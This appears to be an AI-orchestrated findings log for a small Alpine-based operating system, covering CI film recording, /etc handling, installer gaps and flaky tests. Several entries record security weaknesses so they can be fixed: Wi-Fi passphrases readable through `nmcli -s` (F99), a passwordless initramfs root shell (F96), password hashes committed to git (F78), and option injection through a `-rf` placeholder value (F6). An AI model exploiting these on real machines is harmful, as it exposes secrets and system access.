- F69 (CI report, B, OPEN 2026-12-25, from the owner, after F68: "facciamo girare i test testuali in terminale, cosi' possiamo vederli", let us run the text tests in a terminal, so that we can see them): the text tests are host scripts that boot virtual machines and talk to them over the serial console; the report shows their counts and the Actions log holds their output, but nobody can watch them run. Decision of the orchestrator: each test of the list runs in a terminal (a pseudo-terminal of fixed size, so that what a test and its guest draw is drawn as on a real one), its output is recorded with its timing (one recording per test, the same bytes the Actions log already shows, nothing more), and the page of the run replays each recording in a terminal player, with speed control and seeking; bounded in size and kept for a bounded number of runs. A rendering of the recordings into the video of F68 is a later step, if the owner wants a single film. Worker on `task/F69` 2026-12-25. CHANGED by the owner the same day: asked "a replayable terminal player per test on the run's page, or one single video?", the answer was "One single video". So: the recordings stay (an intermediate product, in the job's artifact, not on the site), no terminal player; one film per run, rendered offline from the recordings (a title card and the terminal of each test in order, idle time compressed, sped up to a few minutes, a closing card with the results), the graphical smoke test in its place (its still pictures until F68 gives real motion, through a small interface left for it), shown at the top of the run's page with the tests listed under it as seek points; bounded in size, kept for a bounded number of runs. The growth of the `gh-pages` history per run is to be measured and the options to bound it put to the owner; how that branch's history is handled does not change in this work. BLOCKED 2026-12-25 under rule 8 (two failed CI attempts), waiting for the owner's word on a third. What was tried: branch task/F69, pushed 14f5098 (the tests of the list run in a pseudo-terminal 120x36 and are recorded as asciicast, the log unchanged), 430ef81 (one film from the recordings: pyte, pillow, an ffmpeg from a pinned package; 8x, silences cut to 1 s, at most 30 lines a second; title cards, the graphical pictures, the results; a `<video>` at the top of the run's page with a list of seek points; bound 10 MiB a film, 12 runs kept), cbf0256. Run 51839030349: the imaging package was pinned for two versions of Python and the runner has a third; the report was published without a film, with the reason. Run 51843627606: `ci-list: 25 of 27`: test/ao.sh stopped at `os-data-init: partition device nodes did not appear` (F64, not this branch), and test/film-test.py failed by its own defect (it required no notes, and the runner's build of the fonts is not the known one). In that same run the film was made and accepted: `film.mp4: 338.7 s, 3387 frames at 10 per second, 1280x720, 6922086 bytes (6.60 MiB), rendered in 37.9 s` for 24 minutes of tests; `check: ok, 29 page(s), 1 film(s)`. Not pushed, in the worker's worktree: 91d05fc (merge of main with F66; one assertion of F66's site test now allows the single note that a made-up run has no film; read by the orchestrator, no weakening about the views) and 239cf6e (an unknown build of the fonts is a note, with its own check). The orchestrator looked at the worker's local frames and at the page with the player (the terminal with ok and FAIL lines marked, a view's screen, the seek list). Not verified: the pixels of the film made in CI (the artifact host is not reachable from here), the graphical part in CI. For the owner: each film adds about 6.6 MiB to the history of gh-pages (5 MiB today in all); 12 films are kept on the site but git keeps every one ever published. Options: publish gh-pages as one commit without history (about 85 MiB in all, needs a forced push of that generated branch), or keep films as release assets. THIRD ATTEMPT allowed by the owner 2026-12-26 (one more CI attempt); a new worker continues from the unpushed fix 239cf6e. The third attempt is GREEN: run 51914715145 on bf98b25, `ci-list: 34 of 34`, publish dry run success, film 446.4 s and 5.97 MiB with 34 tests, the desktop's pictures and the results; the local page and frames looked at by the orchestrator. Pull request 42 open, waiting for the review. To do on main: look at the first published film. The growth of gh-pages stays with the owner. Review by the other agent at bf98b25: changes requested, two points, both confirmed: a film whose entries do not fit it is copied and then makes the checker refuse the whole site; the recordings of a run can pass their cap, since each gets at least 4 KiB. Fix round with the worker. Fixed at 86e871a (one judge of a film for add, check and the maker; the recordings stay within the bound of the run): run 51921567179 green, `ci-list: 34 of 34`, publish dry run success, film 446.5 s, 5.98 MiB; the change read by the orchestrator; the reviewer told. FIXED: pull request 42 squash-merged as 10a02af (review by the other agent: no remaining blocker on 86e871a). To do: look at the first film published from main; the growth of gh-pages' history (about 6 MiB a run) stays with the owner. F68 can start. CLOSED 2026-12-26: confirmed on main, run 51927218570 on 10a02af green (`ci-list: 35 of 35`), report published as a4a0ca9 with the first film (7 min 28 s, 6.13 MiB, the bytes the run rendered); frames of the whole film looked at by the orchestrator: terminals, cards, pictures and the table of results are readable. Small flaws seen: two long captions of the pictures are cut with an ellipsis; one character without a glyph is drawn as a box. SUPERSEDED in part by ruling 1.44 (2026-12-26): the text tests leave the film, see F80.
- F70 (ao and /etc, B, OPEN 2026-12-25, from T10.11, stated by its page and test, not reproduced separately by the orchestrator): `ao` refuses to work while /etc holds any staged change that is not committed, and the installed system's user has no way to clear one (the repository is root's, and the user's only route to root is `ao`, see F63): a stray `git add` in /etc, by anybody with root at some time, leaves the person unable to install software until they boot the live medium. Wanted: a decision on what the person can do from the installed system (an `ao` or `rang` verb that shows and settles what is pending, or a documented step). Related to the rule decided for T05.11 (what is left uncommitted is reported). Not claimed.
- F71 (design 08 against the recipe, B, OPEN 2026-12-25, from T08.13): D08.10 runs a typed line with shell syntax as `bash -lc <the line>`, and no variant ships bash, so the launcher's `Run in a shell` row resolves to an error (`bash is not installed`; from the code and its unit test, not run in the image). To decide before T08.14, which runs actions: the row runs the user's login shell (read from the account, never a hard-coded name) with the line as one argument, or bash joins the recipe. Proposal of the orchestrator: the login shell; no package added for one row. Also from the same worker, not reproduced: the ephemeral home of the live session is root-owned; a leftover of the first, defective binary stays in this session's sandbox (`/nonexistent-home/.cache/<id>/launcher/index`, outside the repository; its removal was denied to the worker and is not the orchestrator's to do). DECIDED 2026-12-25 by the orchestrator (the owner was asked and has not answered; reversible): the row runs the account's login shell, read from the account database, with `-lc` and the line as one argument; no package is added for it. This agrees with the design's own line that bash is to be the login shell of the account (T08.1): once that is so, the row runs bash as D08.10 says. T08.14 implements it and amends the sentence of D08.10.
- F72 (ao and /etc, B, OPEN 2026-12-25, from T05.11's worker): (1) `ao add`, `ao rm` and `ao try` on main still commit every path of /etc that became dirty while they ran; routing them through the rule of T05.11 (what apk's database and the content account for; the rest left and reported) is about 60 lines in cli/src/pkg.rs plus a decision on what `ao try` records. (2) D05.1a says `/etc/machine-id` is ignored by the repository of /etc; the installer's `.gitignore` does not ignore it, so it is committed. To do after pull request 28 lands; (1) is the natural content of T05.7's neighbourhood. Not claimed.
- F73 (2026-12-25, found by the T08.13 worker while merging main after T05.11): D03.14 bounds `rang --help` and `ao --help` at 25 lines and `help_fits_budget` asserts it; the help prints one line per verb; `rang` on main has 24 verbs (25 lines, exactly the bound), so the next verb of any task (`rang launcher` first) fails the test, and the design names many more verbs. Decided by the orchestrator (the owner may overrule): the bound and the test stay; a binary whose verbs do not fit one per line prints them in groups (group, verb names, wrapped), with a closing line that `<binary> <verb> --help` says what a verb does; a binary that fits prints what it prints today; the man pages keep every summary; D03.14 is amended. IN PROGRESS: worker on branch task/F73; pull request 36 (T08.13) waits for it. IN REVIEW: pull request 39 (4378ce5, a4539b8, merge c22cc69). Run 51856241579 on c22cc69 green: `ci-list: 29 of 29`, agent.sh 38, agent-context.sh 98, `UKI identical`; `cargo test` 211 (204 on main), `help_fits_budget` untouched. Groups: system, software, agent, session, hardware, data, network. `ao --help`, today's `rang --help` and both man pages are unchanged by a byte; `<verb> --help` now prints the summary for every verb (stubs answered `unknown flag: --help` before). scripts/agent-context reads the verbs from `--man` now. Not verified: the compact form on a booted image. For pull request 36: the launcher's row needs its group, and the every-verb help test must not start the helper. FIXED 2026-12-25: pull request 39 squash-merged as 2b91d6a (review by the other agent: no blocker at c22cc69; 211 of 211 on its own build; a scratch build with a 25th verb printed the grouped help in nine lines; it asks to recheck the launcher merge's group and the every-verb help test on that merge's own CI). The T08.13 worker was resumed for its merge (group `session`, `rang launcher --help` without starting the helper, no skip in the every-verb test); the T05.6 worker gives `cnf` its row (group `software`). Confirmed on main: run 51862971421 on 2b91d6a, test and publish success, `ci-list: 29 of 29`.
- F74 (2026-12-25, reported by the T05.7 worker): in `ao`, a verb word typed after a flag (`ao --yes add ...`, and the same for try, rm, search, list, info) is taken as a package name; no package has such a name in the pinned release, so apk refuses and nothing is installed, but the message is about a package that does not exist instead of the usage. T05.7 fixed this for the word `mise` only. OPEN, unowned.
- F75 (T05.7, T05.6; found by the worker of T05.7 2026-12-26): `mise` typed where it is missing answers `Install with: ao --core mise`, from the entry of the system package in commands/generated/apk.cmd, while D05.4 rejects that package and wants `ao mise`. The database needs an entry that means the route itself, or an override. With it: `ao mise <tool>` sets MISE_ALL_COMPILE and MISE_NODE_COMPILE on the child, but a flag for one language of the caller (MISE_PYTHON_COMPILE=true) still reaches mise; test whether mise then compiles, and make the promise and the code agree. OPEN; after pull request 41, unless its reviewer asks for it there. The reviewer left it open here; pull request 41 is on main (943fa08): ready to do. With a worker since 2026-12-26 (branch task/F75). IN REVIEW: pull request 45 (c469f48). Run 51927692321 on 48a031e green, log read by the orchestrator, `ci-list: 33 of 33`, cnf.sh 54, mise.sh 27, gen-commands.sh 56, `UKI identical`; main merged since without conflict (cli 260 unit tests, views green), its run decides. The entry is `mise mise`, the route itself, for that name only. In mise a language's own setting wins over the general one and a general false still falls back to a compile, so the route and the login profile set false for node, python, ruby and erlang; `cargo:` and `go:` tools are not covered and the texts say so. The other agent on c469f48: code checks pass, the run of that head (51932657813) must confirm it. FIXED 2026-12-26: squash-merged as cc84acb; run 51932657813 on c469f48 green, `ci-list: 36 of 36`, cnf.sh 54, mise.sh 27, gen-commands.sh 56, `UKI identical`. Not verified: the message for ruby and erlang on the installed system. Main's run 51938220374 on cc84acb green, `ci-list: 36 of 36`, report published (308ac8b).
- F76 (gap in the plan, B, OPEN 2026-12-26, from the worker of T02.3): the live medium of the hardware variants carries no driver for a physical network card (but e1000) and no firmware, and no task owns it; T11.20 picks firmware for the INSTALLED system, which needs the network first. Without it a real laptop cannot install from this medium. Measured by the worker: network drivers about 16 MB in xz, all modules of linux-lts about 70 MB; firmware not measured here (sets in R02.7). To become a task once pull request 47 has landed: which cards, which firmware, the size. Now task T02.17 (2026-12-26).
- F77 (gap in the design, B, OPEN 2026-12-26, from T08.16): D08.10 lists the system rows `lock`, `log out`, `reboot`, `power off`, `display` and `network` and names no verb for them, and no task builds one. To decide in D08.10 and D03.7: the natural names are `rang power reboot` and `rang power off` next to `rang power suspend` (T03.4), `rang lock` and `rang logout` with the login (T08.1) and the lock screen; `display` and `network` as views. T08.16 closes only when these exist.
- F78 (security, overlay/usr/sbin/installer and cli/src/pkg.rs, A, FIXED 2026-12-26, from T05.13): the installer commits `/etc/shadow` to the `/etc` repository and `rang apply` keeps committing it, so the history keeps every password hash for good; D04.14 and D05.1a say so, X22 forbids it (hashes, SSH host keys, network secrets, `machine-id`, LUKS key files), and `00-cross-area.md` wins over the area files. The repository is root-only (0700, objects 0600), so nothing is exposed on the machine itself; it would be with `rang rebuild --from` a copy of it (T11.19). Fixed inside T05.13. Fixed in pull request 53, in review. FIXED: merged as ff9f8d5.
- F79 (tests, cli/src/pkg.rs, B, OPEN 2026-12-26, from T05.13): seven unit tests that need git are SKIPPED in every CI run, because the build container has none; they run only on a developer's machine. To decide: git in the locked test tools, or those tests on the installed disk.
- F80 (CI report, A, OPEN 2026-12-26, ruling 1.44): the film of a run shows the text tests for seven minutes and 20 s of a test session (a sway with no screen, a red test bar, no login, windows that open by script). The owner wants the installed system in use: the login, sway, the browser, `vw` typed in a terminal, the launcher. To do: one film of one to two minutes of the screen of the installed system, driven through its keyboard and mouse; no text test and no card of results in it. With a worker since 2026-12-26 (branch task/F80). First run 51966233975 (c26212d): 42 of 43, red only on F88, not counted; no film was made, because a red list skipped the desktop smoke test. Changed: a red test no longer costs the film. 2026-12-26: run 51974154939 on ce6b589 green, 46 of 46; film of 92.6 s, 1280x800, 2.88 MiB, 16 parts from the disk's passphrase through login, sway, views, `rang session`, launcher and browser back to the login; five of its six stills looked at by the orchestrator show the desktop in use. The sixth has names of accounts from the live feed of the web page: 9a9093d scrolls less, run 51980926585 under way. Run 51980926585 on 9a9093d green, film of 97.5 s, all 16 parts. In review: pull request 60 (f15f211, main and F87 merged in, run 51989135438 under way). Review of f15f211: one change, with the worker: no picture is taken while a secret is typed, and pictures start again only when the question's line is shown empty by its pixels (a reader of glyphs is no proof). Run 51989135438 on f15f211 green, with its film; the review change comes on top. The change is in: ad449aa (main merged in), run 51997892799 under way; the orchestrator ran `test/film-test.py`: green, and 16 checks fail with the recorder before the change. Re-review asked. Re-review of ad449aa: no blocker; to be merged when the run is green. Run 51997892799 on ad449aa green, 49 of 49, but WITHOUT a film: the new check stopped at the passphrase, probably a message of the kernel on the screen while it was typed (not proved). Not merged; back with the worker: a quiet console, a wait until the screen is still, numbers in the failure. The same check let the film of T08.1's run 52002245487 through: the stop is intermittent. Run 52013773472 on 1aa9286, with the worker's correction, under way. Review of 1aa9286: no source blocker left; the merge waits for a green run that has made the whole film. FIXED 2026-12-26: pull request 60, squash-merged as 069ed32 after run 52013773472 on 1aa9286 (49 of 49, film of 96.0 s with all 16 parts, 1.62 MiB; four more starts without anything at the questions) and the review of the other agent. Published from main: run 52021563014 on 069ed32, 49 of 49, film of 97.3 s with all 16 parts, looked at by the orchestrator.
- F81 (blocker for daily use, overlay/usr/sbin/installer and the plan, A, FIXED 2026-12-26, found by the orchestrator in the review of T11.20): nothing on the installed system rebuilds the boot image after a kernel upgrade. The installer writes `/boot/efi/Alpine/linux-lts.efi` once; `secureboot-hook`, which D02.9 gives that work, is not installed and comes with Secure Boot in M4 (T02.14, T09.13). An `apk upgrade` with a new linux-lts replaces `/lib/modules` and leaves the old kernel in the boot image, without its modules. Read in the code and the package list, not reproduced. Rebuilding does not need signing: task T02.18. In review 2026-12-26: T02.18, pull request 57. FIXED: merged as 9191ca8.
- F82 (minor, installer, B, OPEN 2026-12-26, from T11.20): `sof-firmware`, which the sound of many laptops needs, is named by `installer plan` and not picked, because it is not a linux-firmware package. Decided by the orchestrator: it is picked where the map names it, together with the sound of the desktop set (T03.6, T08.3), since the base system plays no sound.
- F83 (blocker, CI, A, OPEN 2026-12-26): the job `test` of the workflow `vm` is about to pass its limit of 60 minutes: 58 min 48 s on main (run 51947303038, green, 41 of 41), 52 to 53 min on the branches; every task adds minutes. Largest: variants.sh 629 s, reproducible.sh 289 s, `build.sh all` 255 s, os-data-init.sh 226 s. Task T10.18: first the limit, then jobs in parallel.
- F84 (installer, A, OPEN 2026-12-26, from T03.9, read in the code): the installed system gets ifupdown-ng and not NetworkManager with iwd, and a Wi-Fi network joined during the installation is not carried over: a laptop without a cable has no network after its first start. To be a task once T11.20 and T03.9 are merged (`installer`, D11.1). Task T11.21.
- F85 (minor, C, OPEN 2026-12-26, from T03.9): the connectivity probe of Q03.1 has no URL and no task; the agent skill `os-network` says that NetworkManager is not installed, wrong on the live core-hw and desktop media once T03.9 is merged (goes with T02.17).
- F86 (minor, tests, C, OPEN 2026-12-26, from the review of T05.13): the list of secret files of X22 is written twice, in `diff::secret_kind` (cli/src/diff.rs) and in the installer's `write_etc_gitignore`; each has its test, nothing compares them. A unit test that reads the installer's list would do.
- F87 (tests, A, FIXED 2026-12-26, from T10.18): the launcher tests end a tmux server with `kill-server` and start the next one at once; the new client can reach the old server while it ends (`server exited unexpectedly`), and the test is red. On main too, since T08.16 (test/launcher-actions.sh). With a worker (branch task/F87). In review: pull request 56 (2e0a248), run 51974661474; merged first. Second case: branch task/T05.13, run 51968073690, 44 of 45. Review of pull request 56: the callers have to heed a server that does not end; being changed. Review at 2e0a248: resolved; waits for its run. FIXED: pull request 56 squash-merged as 155dc29, run 51974661474 on 2e0a248 green, 47 of 47. Main run 51982554320 on 155dc29 green, 47 of 47, published as 770780a.
- F88 (tests, A, FIXED 2026-12-26, from T10.18): the bound of 5 s to OS-READY on core-hw (T02.3, in test/services.sh and test/hw-boot.sh) is an absolute time on runners that differ by half: core-hw booted in 3.0 to 3.8 s in most runs and in 4.8 s (5.4 s with the services and a card) in run 51965325159. A slow runner makes a good image red. Decided: the bound stays 5 s; it is judged against the time core-vm takes on the same runner, so that a slow machine is told apart from a slow image, and both numbers are printed. The budget itself is T03.2's. With F87. Second case: T02.17, run 51965042210, 5.1 s. Third case: branch task/F80, run 51966233975, 5.1 s with core-vm at 3.0 s. Most urgent of the open findings: it stops T02.17, T10.18 and F80. In review: pull request 56 (2e0a248), run 51974661474; merged first. FIXED: pull request 56 squash-merged as 155dc29, run 51974661474 on 2e0a248 green, 47 of 47.
- F89 (release, B, OPEN 2026-12-26, from T02.17): the packages the network pack of the medium is made from (recipe/net-pack.lock) are not in the SBOM, and the licence of wireless-regdb is on the medium as a notice, not as the original text. Both before a public release (with T01.1).
- F90 (security updates of the installed system, B, OPEN 2026-12-26, from T02.18): (a) a new `intel-ucode`, `amd-ucode`, `mkinitfs` or `cryptsetup` without a new kernel does not rebuild the boot image, so a microcode fix waits for the next kernel; (b) when a rebuild fails `apk` still ends with status 0 and the message is the only sign, and running it again needs root: `ao` and `rang apply` could look at the image after a transaction, say so with a status of their own and offer the retry. To be placed with T05.12. Part (b) is in pull request 62 (exit status 5); (a) stays open.
- F91 (test, B, FIXED 2026-12-26): `test/services.sh` allows a network card a fixed 1.5 s of boot time; on a slow runner the desktop took 13.2 s with it and 11.7 s without, and run 51974726202 (task/T05.13) was red on that line alone. In twelve runs the ratio is 1.06 to 1.13 for both variants: over the margin it is to be judged by the ratio, as F88 does. In review: pull request 58 (cbd75c4), run 51982450310 under way. Review by the other agent: a cap on the added seconds is missing (3.5 s on top of 20 s would pass), confirmed, being added. The cap is in d9b2520 (red from 3 s more on), run 51988907429 under way; cbd75c4 was green (51982450310). Re-review of d9b2520: no blocker; to be merged when the run is green. FIXED: run 51988907429 on d9b2520 green, 47 of 47; pull request 58 squash-merged as ee980b5. Other bounds in seconds under `test/` were read over: none of this shape. Nearest to its limit: the launcher's box is back in 1.60 s at worst, limit 2 s. Not known: the time the `timeout 1` and `timeout 3` calls in `test/installer-run.sh` really take, nothing logs it.
- F92 (blocker for real hardware, overlay/usr/sbin/installer, A, OPEN 2026-12-26, seen by the workers of T08.1 and F80, confirmed by the orchestrator): the installed system starts with `console=ttyS0` and nothing else, so the question for the disk's passphrase and every message of the boot go to the serial line. On a machine with a screen and no serial line the person sees no question and cannot start the system. Hidden because the tests type on the serial line; the film adds `console=tty0` from outside. Task T02.19.
- F93 (look of the installed system, B, OPEN 2026-12-26, seen in the film of F80): (a) the text login shows the base distribution's own banner and message of the day, with advice for its setup tool (gone from the first console with T08.1, still there on others and over a terminal login); (b) `fsck.vfat: No such file or directory` at every boot, the ESP is never checked: a package is missing; (c) the launcher says `net:off` while online (T08.2); (d) `vw` draws its charts with `#`, one row for each value; (e) the bar of `rang session` is tmux's default green and not of the palette of D08.10; (f) the kernel's messages run over the question for the passphrase (T02.19). Parts (a), (b) and (e) with a worker since 2026-12-26 (branch task/F93). Run 52020852616 on c9d42c4: 53 of 53; pull request 66, in review; main (F80, T08.1) is taken in and a run made before it lands. Part (d), and the raw line of the network in the launcher, as F98. Review of c9d42c4: the texts and colours are fine; the check of the ESP has to stop on any doubt before it repairs (list, classification, umount, sync; the copies are its own). With the worker.
- F94 (cli/src/pkg.rs, T05.11, B, OPEN 2026-12-26, from T05.12, read from the code, not reproduced): `ao` or `rang apply` killed between moving the branch of /etc and renaming git's index leaves `/etc/.git/index.lock`, and once that is removed /etc shows staged changes until `git -C /etc reset`. `rang rollback` repairs its own case; the two others should do the same. With the worker of T05.12 (branch task/F94, stacked on task/T05.12), first run 52011568758 on bba1e5c under way. Red, 51 of 52: the behaviour holds, but `ao`'s cleanup prints git's raw error instead of its own line when /etc/.git cannot be read; with the worker.
- F95 (2026-12-26, T02.19's worker): the keyboard layout is US everywhere: at the passphrase of the disk, on the text console, on the live medium. The installer never asks for one, although area 3 says that it does; T04.11 is for the live medium only, so the installed system has no task for it. Someone with another keyboard types a passphrase they did not mean, the same way in both places, until a layout is set: then it no longer matches. To be decided: the question in the installer, before the first secret is typed; the layout in the initramfs, on the console and in the desktop. With the worker of T11.21 since 2026-12-26 (branch task/F95).
- F96 (2026-12-26, T02.19's worker): after five wrong passphrases the initramfs opens a root shell without a password on the console. The disk stays locked, but the ESP, with its boot images, can be written from there. It was so before as well, on the serial line. To be weighed against the threat model (whoever stands at the machine can also take the disk out): ask again without end, or switch off, instead. Unowned.
- F97 (2026-12-26, T08.1's worker): with the console on the screen (T02.19) and the login by itself (T08.1), the last lines of OpenRC are written over the prompt of the shell; the film's disk only hides it. With T08.1's worker (branch task/F97, on top of T08.1).
- F98 (look of `vw run`, B, OPEN 2026-12-26, seen in the film): headings of `=` and `-`, charts of `#`, buttons in brackets; it does not look like one program with the launcher (D08.10). With F80's worker (branch task/F98), D07.2 to be amended. Pictures of the first draft, before and after, shown to the owner 2026-12-26.
- F99 (Wi-Fi passphrases, B, OPEN 2026-12-26, T11.21's worker): with `auth-polkit=false` in NetworkManager.conf any local user, and so any program of theirs, reads the passphrase of a saved network with `nmcli -s`, on the live medium and on the disk, although the file is root's with mode 0600. Ways out: `auth-polkit=root-only` (no change of network without doas), polkit (4 packages, 0.8 MiB, a daemon), or one D-Bus rule that denies GetSecrets to all but root (no package; connecting and changing still work, a cloned profile lacks its passphrase, nmtui not tried). The orchestrator recommends the last; asked of the owner. The other agent recommends the D-Bus rule too, tested with nmtui, creating and changing a connection, autoconnect and the agent.
- F100 (page of a run, C, OPEN 2026-12-27, seen on the page of run 52021563014): the film begins with QEMU's "Guest has not initialized the display (yet).", which is also what the page shows before play. The film begins with the machine's first picture, and the video gets a still of the session as its poster. With the worker of T02.19. Done locally 2026-12-27 (c9e6d5c, pushed with T02.19 when T08.1 is on main); the poster is checked in that run.
- F101 (CI, C, OPEN 2026-12-27): the job `publish` of a branch checks the whole published site with the branch's own `site/check.py`; after a change of the site's form on main (F80) every older branch ends red there although its tests pass. On a branch only the page of its own run needs the check. Unowned; until then: take main in.
- F9 (minor, `vm` script, B): killing the `vm` client (e.g. `timeout`) leaves the QEMU
  container running; one ran 6 h until killed by hand on 2026-12-22. Fix: name the
  container and `docker kill` it from an EXIT/INT/TERM trap, plus `--init`.
  CLOSED 2026-12-24 by T10.2 (merge eb8aa26): flock watchdog in ./vm and test/vm; kill -9 of ./vm leaves no container.
- F8 (major, task 2.5 -> 4.2b, B): mkinitfs is removed by deleting its `D:` line from
  the installed apk database; `apk add`/`apk fix` inside the guest against this
  database is untested and may pull mkinitfs back or fail. Verify (and fix) first in
  4.2b.
  CLOSED 2026-12-24 by T05.4 (merge af7d5a9): stub package provides initramfs-generator; kernel upgrade proven.
- F6 (major, task 8.1 -> 8.2, B): a placeholder value starting with `-` can be read as
  an option by the target program (e.g. `rm {file}` with `-rf`). Fix in 8.2: `check`
  warns on placeholders not preceded by `--`, the renderer rejects leading-dash values
  unless the placeholder opts in.
- F7 (minor, task 8.1, A): binary `view` collides with vim (`/usr/bin/view -> vim`),
  not with busybox 3.25. Rename together with the product name (1.17); candidate `vw`.
  CLOSED 2026-12-24 by T07.1 (merge 7e1a860): the binary is `vw`.
- F4 (minor, task 2.3, B): serial getty autologs in as root without password
  (temporary for the harness). Replace with the default user in task 3.1.
- F5 (minor, task 2.3, note): the QEMU container must run as root for /dev/kvm;
  `qemu.py` chowns `out/test/`. Acceptable for a test harness.
- [closed by 2.5, 32055bd] F3 (minor, task 2.2, B): kernel modules are 33 of 49 MB of the rootfs (889
  `.ko.gz`, already gzipped so the outer zstd cannot shrink them); `mkinitfs` and its
  deps are dead weight. Fix in a size-diet task after 2.3: keep only the modules
  the target needs and store them uncompressed so zstd works on the whole cpio.

Closed:
- F1 (minor, 2.1): PRETTY_NAME restored, checks use `grep '^NAME='`. Closed in
  39b5e6b, verified by re-run of the 2.2 done-check (item 6).
- F2 (minor, 2.1): HOME_URL removed. Closed in 39b5e6b, same evidence.

Consolidation status (task 0.5, 2026-12-24): F10 -> T02.12 (X15), first task after approval.
F8 -> T05.4 (X14, stub package; the kernel-upgrade proof is its done-check). F9 -> T10.2. F7 closed by
X1 (binaries `vw` and `vw-gui`; T07.1). F6 -> T07.2 (views 1.1, X9). F4 -> T08.1 and T09.11.
